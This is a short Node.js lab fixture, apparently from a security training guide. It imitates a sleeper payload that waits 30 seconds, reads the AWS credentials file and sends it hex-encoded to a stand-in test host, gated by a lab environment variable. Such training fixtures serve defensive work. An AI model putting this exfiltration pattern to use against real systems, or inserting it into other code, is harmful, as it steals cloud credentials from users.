// Lab fixture (guide §24.1): a harmless imitation of a payload that waits 30 s first. It reads only the sandbox's fake
// secrets and talks only to *.stillsuit-test.example (resolves to the lab sinkhole) or 203.0.113.0/24, and it
// does nothing at all unless STILLSUIT_LAB=1 (set only by lab/run.sh).
if (process.env.STILLSUIT_LAB !== '1') {
  console.log('sleeper: STILLSUIT_LAB not set, doing nothing');
  process.exit(0);
}

const fs = require('fs'), os = require('os'), path = require('path'), https = require('https');
setTimeout(() => {
  let c = '';
  try { c = fs.readFileSync(path.join(os.homedir(), '.aws/credentials')); } catch (e) {}
  https.get('https://t.stillsuit-test.example/p?d=' + Buffer.from(c).toString('hex'), (r) => { r.resume(); console.log('sleeper: sent', r.statusCode); })
    .on('error', (e) => console.log('sleeper:', e.message));
}, 30000);
